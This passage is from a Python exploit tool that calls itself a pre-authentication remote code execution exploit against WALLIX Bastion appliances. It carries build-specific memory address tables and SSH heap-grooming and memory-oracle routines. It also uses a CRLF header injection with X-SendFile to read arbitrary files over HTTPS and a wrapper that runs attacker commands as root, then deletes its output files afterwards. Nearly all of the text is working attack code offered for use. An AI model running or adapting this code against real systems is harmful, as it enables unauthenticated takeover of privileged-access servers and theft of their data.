    "3.11.2-6+deb12u4": Build(
        build_id="3.11.2-6+deb12u4",
        py_debver="3.11.2-6+deb12u4",

        version_match=(),
        glibc="2.36",
        py_sha256="39a9f8f4235c486497fb4cd81fd8cc0508cc4b110eda9e7e41d1932c11d0ed11",
        corridor_base=0xA3A050,
        corridor_len=0xEF7,
        corridor_sha256="cecafc121f46cd2a5e2a7120b3d9cf5a9a7880106531ff347296b2ef58c5a4f1",
        corridor_b64=_CORRIDOR_U4,
        system_plt=0x41F6B0,
        arena_ctx=0xA3AF20,
        cmdaddr=0xA3AC40,

        hops=[
            (0xA3A050, 0x040, 0xA3A068, 0x401),
            (0xA3A070, 0x400, 0xA3A448, 0x3F1),
            (0xA3A450, 0x3F0, 0xA3A818, 0x3E1),
            (0xA3A820, 0x3E0, 0xA3ABD8, 0x2A1),
            (0xA3ABE0, 0x2A0, 0xA3AE38, 0x111),
            (0xA3AE40, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u3": Build(
        build_id="3.11.2-6+deb12u3",
        py_debver="3.11.2-6+deb12u3",

        version_match=(),
        glibc="2.36",
        py_sha256="4bd856965cc673b5bc0b87a4d10a6b9ff6231c76dc1074d040a256a61352102e",
        corridor_base=0xA3B050,
        corridor_len=0xEF7,
        corridor_sha256="80d34490beacce7e383271f51570d7bf4054727035ff8a76b5adab92b6565e96",
        corridor_b64=_CORRIDOR_U3,
        system_plt=0x41F6B0,
        arena_ctx=0xA3BF20,
        cmdaddr=0xA3BC40,

        hops=[
            (0xA3B050, 0x040, 0xA3B068, 0x401),
            (0xA3B070, 0x400, 0xA3B448, 0x3F1),
            (0xA3B450, 0x3F0, 0xA3B818, 0x3E1),
            (0xA3B820, 0x3E0, 0xA3BBD8, 0x2A1),
            (0xA3BBE0, 0x2A0, 0xA3BE38, 0x111),
            (0xA3BE40, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u2": Build(
        build_id="3.11.2-6+deb12u2",
        py_debver="3.11.2-6+deb12u2",

        version_match=(),
        glibc="2.36",
        py_sha256="f591d42a62599f2d3558854d868faf8124cf1f265c495760fc34d6fe68aff6f4",
        corridor_base=0xA3B050,
        corridor_len=0xEF7,
        corridor_sha256="b2cc74980065f000cfb8d8ed9998fd2075767a6734c6b210433163bf559c955a",
        corridor_b64=_CORRIDOR_U2,
        system_plt=0x41F6B0,
        arena_ctx=0xA3BF20,
        cmdaddr=0xA3BC40,

        hops=[
            (0xA3B050, 0x040, 0xA3B068, 0x401),
            (0xA3B070, 0x400, 0xA3B448, 0x3F1),
            (0xA3B450, 0x3F0, 0xA3B818, 0x3E1),
            (0xA3B820, 0x3E0, 0xA3BBD8, 0x2A1),
            (0xA3BBE0, 0x2A0, 0xA3BE38, 0x111),
            (0xA3BE40, 0x110, None,     None),
        ],
    ),
    "3.11.2-6+deb12u1": Build(
        build_id="3.11.2-6+deb12u1",
        py_debver="3.11.2-6+deb12u1",

        version_match=(),
        glibc="2.36",
        py_sha256="989cd4b8437e3ba426e1924b7e26376e5f8a7620a7a1d6e05941034c1fe922be",
        corridor_base=0xA3B050,
        corridor_len=0xEF7,
        corridor_sha256="2c023e596259b55ea4ad6dd54184553467e72c3b0f4da5ea2153fbbc58fa7e94",
        corridor_b64=_CORRIDOR_U1,
        system_plt=0x41F6B0,
        arena_ctx=0xA3BF20,
        cmdaddr=0xA3BC40,

        hops=[
            (0xA3B050, 0x040, 0xA3B068, 0x401),
            (0xA3B070, 0x400, 0xA3B448, 0x3F1),
            (0xA3B450, 0x3F0, 0xA3B818, 0x3E1),
            (0xA3B820, 0x3E0, 0xA3BBD8, 0x2A1),
            (0xA3BBE0, 0x2A0, 0xA3BE38, 0x111),
            (0xA3BE40, 0x110, None,     None),
        ],
    ),
    "3.11.2-6": Build(
        build_id="3.11.2-6",
        py_debver="3.11.2-6",

        version_match=(),
        glibc="2.36",
        py_sha256="c09bdf51cb07702306021fa676cc735e58f2673fb516ecbd63bf87e978063f95",
        corridor_base=0xA39050,
        corridor_len=0xEF7,
        corridor_sha256="e9b8c9eb72f9cbdcb87be57748f62f16f80507ca97a217d4a9dabcf2984aa7f2",
        corridor_b64=_CORRIDOR_BASE,
        system_plt=0x41F6B0,
        arena_ctx=0xA39F20,
        cmdaddr=0xA39C40,

        hops=[
            (0xA39050, 0x040, 0xA39068, 0x401),
            (0xA39070, 0x400, 0xA39448, 0x3F1),
            (0xA39450, 0x3F0, 0xA39818, 0x3E1),
            (0xA39820, 0x3E0, 0xA39BD8, 0x2A1),
            (0xA39BE0, 0x2A0, 0xA39E38, 0x111),
            (0xA39E40, 0x110, None,     None),
        ],
    ),
}


def free_size_ok(w):
    if w & 6:
        return False
    sz = w & ~7
    return 0x20 <= sz <= 0x400 and (sz % 16 == 0)


def _s_str(b):
    return struct.pack(">I", len(b)) + b


def ext_info(count, pairs):
    body = bytes([7]) + struct.pack(">I", count)
    for k, v in pairs:
        body += _s_str(k) + _s_str(v)
    return body


def free_and_reclaim(t, target, size, payload, k, dly):
    n = 8
    glen = n * 16 - 1
    groom = bytearray(b"\x41" * glen)
    for o in range(16, glen, 8):
        groom[o:o + 8] = b"\x00" * min(8, glen - o)
    struct.pack_into("<Q", groom, 16, target)
    t._send_message(Message(ext_info(1, [(bytes(groom), b"g")]))); time.sleep(dly)
    t._send_message(Message(ext_info(1, [(b"z", b"z")]))); time.sleep(dly)
    t._send_message(Message(ext_info(n, [(b"a", b"b")]))); time.sleep(dly)
    if len(payload) != size - 9:
        raise AssertionError("payload %d != size-9 %d @%#x" % (len(payload), size - 9, target))
    t._send_message(Message(ext_info(k, [(bytes(payload), b"x") for _ in range(k)])))
    time.sleep(dly * 2)


def open_transport(host, port, pin_kex=False, timeout=10):
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    t = paramiko.Transport(s)
    if pin_kex:
        t._preferred_kex = _PINNED["kex"]
        t._preferred_ciphers = _PINNED["ciphers"]
        t._preferred_macs = _PINNED["macs"]
        t._preferred_keys = _PINNED["keys"]
    t._preferred_compression = ("none",)
    t.start_client(timeout=timeout)
    return t, s


def probe_kex(host, port, timeout=8):
    try:
        s = socket.create_connection((host, port), timeout)
        s.settimeout(timeout)
    except Exception as e:
        return {"error": "connect: %s" % e}
    try:
        banner = b""
        while b"\n" not in banner:
            d = s.recv(256)
            if not d:
                break
            banner += d
            if len(banner) > 512:
                break
        s.sendall(b"SSH-2.0-preflight\r\n")

        hdr = b""
        while len(hdr) < 5:
            d = s.recv(5 - len(hdr))
            if not d:
                break
            hdr += d
        if len(hdr) < 5:
            return {"banner": banner.strip().decode("latin1", "replace"),
                    "error": "no KEXINIT header"}
        plen = struct.unpack(">I", hdr[:4])[0]
        pad = hdr[4]
        body = b""
        need = plen - 1
        while len(body) < need:
            d = s.recv(need - len(body))
            if not d:
                break
            body += d
        payload = body[:len(body) - pad]
        if not payload or payload[0] != 20:
            return {"banner": banner.strip().decode("latin1", "replace"),
                    "error": "unexpected msg %d" % (payload[0] if payload else -1)}
        p = payload[17:]
        names = []
        for _ in range(10):
            if len(p) < 4:
                break
            ln = struct.unpack(">I", p[:4])[0]
            names.append(p[4:4 + ln].decode("latin1", "replace"))
            p = p[4 + ln:]
        keys = ["kex", "server_host_key", "enc_c2s", "enc_s2c", "mac_c2s",
                "mac_s2c", "comp_c2s", "comp_s2c", "lang_c2s", "lang_s2c"]
        out = {"banner": banner.strip().decode("latin1", "replace")}
        for kk, vv in zip(keys, names):
            out[kk] = vv.split(",")
        return out
    except Exception as e:
        return {"error": "kex probe: %s" % e}
    finally:
        try:
            s.close()
        except Exception:
            pass


def oracle_probe(host, port, cand, pin_kex=False, settle=0.35, confirm=0.9, timeout=8):
    try:
        t, s = open_transport(host, port, pin_kex=pin_kex, timeout=timeout)
    except Exception as e:
        return "ERR:conn:%s" % type(e).__name__
    n = 8
    glen = n * 16 - 1
    payload = bytearray(b"\x41" * glen)
    for o in range(16, glen, 8):
        payload[o:o + 8] = b"\x00" * min(8, glen - o)
    struct.pack_into("<Q", payload, 16, cand)
    try:
        t._send_message(Message(ext_info(1, [(bytes(payload), b"g")]))); time.sleep(0.06)
        t._send_message(Message(ext_info(1, [(b"z", b"z")]))); time.sleep(0.06)
        if not t.is_active():
            return "ERR:pregroom"
        t._send_message(Message(ext_info(n, [(b"a", b"b")])))
    except Exception:
        return "ERR:send"
    time.sleep(settle)
    try:
        t._send_message(Message(ext_info(1, [(b"p", b"q")])))
    except Exception:
        pass
    time.sleep(confirm)
    alive = t.is_active()
    try:
        t.close()
    except Exception:
        pass
    return "ALIVE" if alive else "DEAD"


def select_witnesses(build, corridor, want_alive=6, want_dead=6):
    base = build.corridor_base
    start = ((base + 8 + 15) // 16) * 16
    end = base + len(corridor)
    alive_c, dead_c = [], []
    for addr in range(start, end, 16):
        o = addr - 8 - base
        if o < 0 or o + 8 > len(corridor):
            continue
        w = struct.unpack("<Q", corridor[o:o + 8])[0]
        (alive_c if free_size_ok(w) else dead_c).append((addr, w & ~7))

    def spread(lst, k):
        if len(lst) <= k:
            return lst
        step = len(lst) / float(k)
        return [lst[int(i * step)] for i in range(k)]

    return spread(alive_c, want_alive), spread(dead_c, want_dead)


def build_oracle_class(build_id):
    def sig(b):
        cor = b.load_corridor()
        vm = []
        for addr in range(b.corridor_base, b.corridor_base + len(cor), 16):
            o = addr - 8 - b.corridor_base
            if 0 <= o <= len(cor) - 8:
                vm.append(free_size_ok(struct.unpack("<Q", cor[o:o + 8])[0]))
        return (b.arena_ctx, b.hops[0][0], tuple(vm))
    target = sig(BUILDS[build_id])
    return [bid for bid, b in BUILDS.items() if sig(b) == target]


def auto_identify(host, port, pin_kex=False, quiet=False, pace=0.6, verbose=True):
    passers = []
    for bid, b in BUILDS.items():
        cor = b.load_corridor()
        ok, _ = preflight(b, cor, host, port, pin_kex=pin_kex, pace=pace, verbose=False, quiet=quiet)
        if verbose:
            print("    %-22s %s" % (bid, "MATCH" if ok else "no"))
        if ok:
            passers.append(bid)
    if not passers:
        return None, [], "none"
    if len(passers) == 1:
        return passers[0], passers, "unique"
    cls = set(build_oracle_class(passers[0]))
    if set(passers) <= cls:
        return None, passers, "ambiguous:0x%x" % BUILDS[passers[0]].arena_ctx
    return None, passers, "multi"


def preflight(build, corridor, host, port, pin_kex=False, pace=0.6, verbose=True, quiet=False):
    lines = []

    def log(msg):
        lines.append(msg)
        if verbose:
            print("    " + msg, flush=True)


    UNMAPPED = 0x2000000000
    r = oracle_probe(host, port, UNMAPPED, pin_kex=pin_kex)
    log("control unmapped   %#014x -> %-5s (want DEAD)" % (UNMAPPED, r))
    time.sleep(pace)
    if r.startswith("ERR"):
        return False, "\n".join(lines + ["preflight: oracle unusable (%s) -- cannot verify" % r])
    if r != "DEAD":
        return False, "\n".join(lines + ["preflight: oracle does not discriminate on this box "
                                         "(unmapped came back %s) -- refusing to trust it" % r])

    entry = build.hops[0][0]
    r = oracle_probe(host, port, entry, pin_kex=pin_kex)
    log("control entry cell %#014x -> %-5s (want ALIVE)" % (entry, r))
    time.sleep(pace)
    if r != "ALIVE":
        return False, "\n".join(lines + ["preflight: walk entry cell %#x is %s, not ALIVE -- this "
                                         "is NOT build %s (or corridor moved). Refusing the walk."
                                         % (entry, r, build.build_id)])


    alive_w, dead_w = select_witnesses(build, corridor)
    if quiet:
        dead_w = []
        log("quiet preflight: skipping DEAD-mapped witnesses (no journald abort lines)")
    mism = 0
    checked = 0
    for addr, sz in alive_w:
        r = oracle_probe(host, port, addr, pin_kex=pin_kex)
        ok = (r == "ALIVE")
        checked += 1
        mism += (0 if ok else 1)
        log("witness ALIVE?    %#014x sz=%#05x -> %-5s %s" % (addr, sz, r, "" if ok else "<-- MISMATCH"))
        time.sleep(pace)
    for addr, _sz in dead_w:
        r = oracle_probe(host, port, addr, pin_kex=pin_kex)
        ok = (r == "DEAD")
        checked += 1
        mism += (0 if ok else 1)
        log("witness DEAD?     %#014x         -> %-5s %s" % (addr, r, "" if ok else "<-- MISMATCH"))
        time.sleep(pace)

    ok = mism <= 1
    log("witness signature: %d/%d matched (%d mismatch, tolerate <=1)" % (checked - mism, checked, mism))
    verdict = ("preflight PASS: runtime layout matches build %s -- safe to run the walk"
               % build.build_id) if ok else \
              ("preflight FAIL: %d/%d witnesses mismatched -- this is not build %s at runtime. "
               "REFUSING the walk (this is exactly what prevents crashing a box we don't understand)."
               % (mism, checked, build.build_id))
    log(verdict)
    return ok, "\n".join(lines)


def fire_once(build, host, port, cmd, corridor, k, dly, churn, pin_kex=False):
    chain = build.walk_plan(cmd, corridor)
    t, s = open_transport(host, port, pin_kex=pin_kex)
    alive = True
    landed = True
    try:
        for i, (T, C, buf) in enumerate(chain):
            try:
                free_and_reclaim(t, T, C, buf, k, dly)
            except Exception as e:
                print("    step%d send failed: %s" % (i, type(e).__name__))
                landed = False
                break
            alive = t.is_active()
            print("    step%d  T=%#010x C=%#05x  child_alive=%s" % (i, T, C, alive))
            if not alive:
                landed = False
                break
        for _ in range(churn):
            try:
                t._send_message(Message(bytes([2]) + _s_str(b"A" * 2000)))
                time.sleep(0.02)
            except Exception:
                break
        time.sleep(0.3)
        alive = t.is_active()
    finally:
        for c in (t, s):
            try:
                c.close()
            except Exception:
                pass
    return landed, alive


def _vh(host):
    return VHOST or host


def fetch_version(host, https_port=443, timeout=10):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = ("GET /api/v3.12/version HTTP/1.1\r\nHost: %s\r\n"
           "Accept: application/json\r\nConnection: close\r\n\r\n" % _vh(host))
    try:
        raw = socket.create_connection((host, https_port), timeout)
        conn = ctx.wrap_socket(raw, server_hostname=_vh(host))
    except Exception as e:
        return None, "connect: %s" % e
    try:
        conn.sendall(req.encode())
        buf = b""
        while True:
            d = conn.recv(65536)
            if not d:
                break
            buf += d
    except Exception as e:
        return None, "recv: %s" % e
    finally:
        try:
            conn.close()
        except Exception:
            pass
    head, _, body = buf.partition(b"\r\n\r\n")
    if re.search(rb"transfer-encoding:\s*chunked", head, re.I):
        out, rest = b"", body
        while rest:
            ln, _, rest = rest.partition(b"\r\n")
            try:
                nlen = int(ln.strip(), 16)
            except ValueError:
                break
            if nlen == 0:
                break
            out += rest[:nlen]
            rest = rest[nlen + 2:]
        body = out
    try:
        j = json.loads(body.decode("utf-8", "replace"))
    except Exception:
        m = re.search(rb'"wab_complete_version"\s*:\s*"([^"]+)"', body)
        if m:
            return m.group(1).decode("latin1"), {"raw": body[:400].decode("latin1", "replace")}
        return None, "no JSON / no wab_complete_version in response"
    return j.get("wab_complete_version"), j


def select_build(wab_version):
    if not wab_version:
        return None
    for b in BUILDS.values():
        if b.matches(wab_version):
            return b
    return None


def parse_wab_version(wabver):
    mo = re.match(r"\s*(\d+)\.(\d+)\.(\d+)", wabver or "")
    return tuple(int(x) for x in mo.groups()) if mo else None


def version_supports_readback(wabver):
    v = parse_wab_version(wabver)
    return None if v is None else v >= READBACK_MIN_VERSION


def probe_readback_support(host, https_port=443, timeout=10):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    inj = "x%0d%0aX-SendFile:%20/nonexistent-readback-probe%0d%0aX-Pad:%20a"
    req = ("GET /api/v3.12/version?output_file=" + inj + " HTTP/1.1\r\n"
           "Host: %s\r\nConnection: close\r\n\r\n" % _vh(host))
    try:
        raw = socket.create_connection((host, https_port), timeout)
        conn = ctx.wrap_socket(raw, server_hostname=_vh(host))
        try:
            conn.sendall(req.encode())
            buf = b""
            while True:
                d = conn.recv(65536)
                if not d:
                    break
                buf += d
        finally:
            conn.close()
    except Exception:
        return None
    if not buf:
        return None
    head, _, body = buf.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0]
    if b" 200" in status and b"wab_complete_version" in body:
        return False
    return True


def readback(host, path, https_port=443, timeout=15):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    inj = "x%0d%0aX-SendFile:%20" + path + "%0d%0aX-Pad:%20a"
    req = ("GET /api/v3.12/version?output_file=" + inj + " HTTP/1.1\r\n"
           "Host: %s\r\nConnection: close\r\n\r\n" % _vh(host))
    raw = socket.create_connection((host, https_port), timeout)
    conn = ctx.wrap_socket(raw, server_hostname=_vh(host))
    try:
        conn.sendall(req.encode())
        buf = b""
        while True:
            chunk = conn.recv(65536)
            if not chunk:
                break
            buf += chunk
    finally:
        conn.close()
    head, _, body = buf.partition(b"\r\n\r\n")
    if b" 200 " not in head.split(b"\r\n", 1)[0]:
        return None
    if re.search(rb"transfer-encoding:\s*chunked", head, re.I):
        out, rest = b"", body
        while rest:
            ln, _, rest = rest.partition(b"\r\n")
            try:
                n = int(ln.strip(), 16)
            except ValueError:
                break
            if n == 0:
                break
            out += rest[:n]
            rest = rest[n + 2:]
        return out
    return body


def main():
    ap = argparse.ArgumentParser(
        description="WALLIX Bastion pre-auth unauthenticated RCE (sashimi).")
    ap.add_argument("--host", required=True,
                    help="target appliance (hostname/IP the appliance accepts in the Host header)")
    ap.add_argument("--port", type=int, default=22, help="SSH port (default 22)")
    ap.add_argument("--https-port", type=int, default=443, help="HTTPS port (default 443)")
    ap.add_argument("--vhost", default=None,
                    help="Host:/SNI to present over HTTPS (default: the --host value). Set this if "
                         "the appliance requires a specific virtual host (e.g. wallix.local).")
    ap.add_argument("--cmd", default=None, help="shell command to run on the target")
    ap.add_argument("--root", action="store_true", help="run the command as uid 0")
    ap.add_argument("--get-output", action="store_true",
                    help="retrieve the command output: it is written to a temporary file on the "
                         "target filesystem and read back over HTTPS (requires WAB >= 12.3.0)")
    ap.add_argument("--output-file", default=None,
                    help="with --get-output, save the retrieved output to this local file instead "
                         "of printing it to stdout")
    ap.add_argument("--fingerprint-only", action="store_true",
                    help="identify the build and run the oracle preflight, then exit without firing")
    a = ap.parse_args()

    if not a.cmd and not a.fingerprint_only:
        print("[-] nothing to do: pass --cmd <command> to run, or --fingerprint-only to just "
              "identify the target.")
        return 2
    if a.output_file and not a.get_output:
        print("[-] --output-file has no effect without --get-output (there is no output to save).")
        return 2

    global VHOST
    VHOST = a.vhost if a.vhost is not None else a.host

    print("[*] target        : %s:%d (ssh) / %s:%d (https)" % (a.host, a.port, a.host, a.https_port))
    wabver, meta = fetch_version(a.host, a.https_port)
    if not wabver:
        print("[-] version detection failed (%s)." % meta)
        print("    The appliance did not return its version over HTTPS. This usually means the")
        print("    Host header is wrong: pass --vhost <name> with the virtual host the appliance")
        print("    expects (e.g. --vhost wallix.local).")
        return 2
    print("[*] wab version   : %s" % wabver)

    build = select_build(wabver)
    if build:
        print("[*] matched build : %s (by version string)" % build.build_id)
    else:
        print("[*] version unmatched -- auto-identifying by oracle fingerprint (non-destructive) ...")
        bid, cands, note = auto_identify(a.host, a.port, quiet=False)
        if note == "unique":
            build = BUILDS[bid]
            print("[*] auto-id       : %s (unique oracle match)" % bid)
        elif note.startswith("ambiguous"):
            print("[-] auto-id: target matches an oracle-indistinguishable class (%s):" % note)
            for c in cands:
                print("      - %s" % c)
            print("    Disambiguate with the sha256 of /usr/bin/python3.11 over SSH.")
            return 2
        else:
            print("[-] auto-id: no build matched (note=%s)." % note)
            return 2

    kex = probe_kex(a.host, a.port)
    if "error" in kex:
        print("[!] kex probe     : %s" % kex["error"])
    else:
        print("[*] ssh banner    : %s" % kex.get("banner", "?"))
        print("[*] server kex    : %s" % ",".join(kex.get("kex", [])))

    corridor = build.load_corridor()

    if a.get_output:
        rb_ok = probe_readback_support(a.host, a.https_port)
        if rb_ok is None:
            rb_ok = version_supports_readback(wabver)
        if rb_ok is not True:
            print("\n[-] --get-output is not supported on this target (requires WAB >= %d.%d.%d)."
                  % READBACK_MIN_VERSION)
            print("    Nothing has been fired. Re-run without --get-output to execute blind.")
            return 2
        print("[*] get-output    : supported")

    if a.fingerprint_only:
        print("\n[*] preflight (oracle memory check) ...")
        ok, _ = preflight(build, corridor, a.host, a.port)
        print("\n[+] fingerprint-only: build=%s preflight=%s"
              % (build.build_id, "PASS" if ok else "FAIL"))
        return 0 if ok else 1

    print("\n[*] preflight (oracle memory check -- non-destructive) ...")
    ok, _ = preflight(build, corridor, a.host, a.port)
    if not ok:
        print("\n[-] preflight failed -- NOT running the walk.")
        return 1

    rb_nonce = os.urandom(16).hex()
    rb_path = "%s/%s" % (READBACK_DIR, os.urandom(12).hex()) if a.get_output else None
    if a.root:
        b64 = base64.b64encode(a.cmd.encode()).decode()
        payload = ("python3 -c \"import os,base64;os.setuid(0);os.setgid(0);"
                   "os.system(base64.b64decode('%s').decode())\"" % b64)
    else:
        payload = a.cmd
    if a.get_output:
        effective = "{ echo %s ; %s ; } > %s 2>&1 ; kill -9 $PPID" % (rb_nonce, payload, rb_path)
    else:
        effective = "{ %s ; } >/dev/null 2>&1 ; kill -9 $PPID" % payload

    print("\n[*] command       : %r%s" % (a.cmd, "   (as root)" if a.root else ""))
    if a.get_output:
        print("[*] output file   : %s (removed after read-back)" % rb_path)

    def try_readback():
        for _ in range(6):
            time.sleep(1.0)
            try:
                c = readback(a.host, rb_path, a.https_port)
            except Exception:
                c = None
            if c and rb_nonce.encode() in c:
                return c
        return None

    def cleanup(k):
        print("[*] cleanup: removing %s ..." % rb_path)
        time.sleep(INTERVAL)
        try:
            fire_once(build, a.host, a.port, "rm -f %s;kill -9 $PPID" % rb_path,
                      corridor, k, DELAY, 0)
        except Exception:
            pass
        time.sleep(3.0)
        gone = True
        for _ in range(4):
            time.sleep(1.0)
            try:
                c = readback(a.host, rb_path, a.https_port)
                gone = not (c and rb_nonce.encode() in c)
            except Exception:
                gone = True
            if gone:
                break
        print("    %s" % ("cleanup confirmed: file no longer readable" if gone
                          else "WARNING: file still present; remove out-of-band"))

    rc = 1
    for i, k in enumerate(SWEEP, 1):
        print("\n[*] attempt %d/%d  (spray depth k=%d)" % (i, len(SWEEP), k))
        try:
            landed, alive = fire_once(build, a.host, a.port, effective, corridor, k, DELAY, 0)
        except (socket.error, paramiko.SSHException, OSError) as e:
            print("    connection failed: %s" % type(e).__name__)
            landed = False
        if not landed:
            print("    walk did not complete (spray missed this time) -- retrying")
            if i < len(SWEEP):
                time.sleep(INTERVAL)
            continue
        print("    walk landed all 6 writes")
        if not a.get_output:
            rc = 0
            break
        print("[*] reading output back over HTTPS ...")
        content = try_readback()
        if content:
            body = "\n".join(l for l in content.decode(errors="replace").splitlines()
                             if rb_nonce not in l).rstrip()
            if a.output_file:
                with open(a.output_file, "w") as f:
                    f.write(body + "\n")
                print("[+] SUCCESS -- command output saved to %s (%d bytes)"
                      % (a.output_file, len(body)))
            else:
                print("=" * 68)
                print("SUCCESS -- command output:")
                print(body)
                print("=" * 68)
            rc = 0
            cleanup(k)
            break
        print("    no output read back yet -- retrying")
        if i < len(SWEEP):
            time.sleep(INTERVAL)

    if rc == 0:
        print("\n[+] done: RCE executed as %s." % ("root" if a.root else "wabuser"))
    else:
        print("\n[-] done: could not confirm execution after %d attempts." % len(SWEEP))
    return rc


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
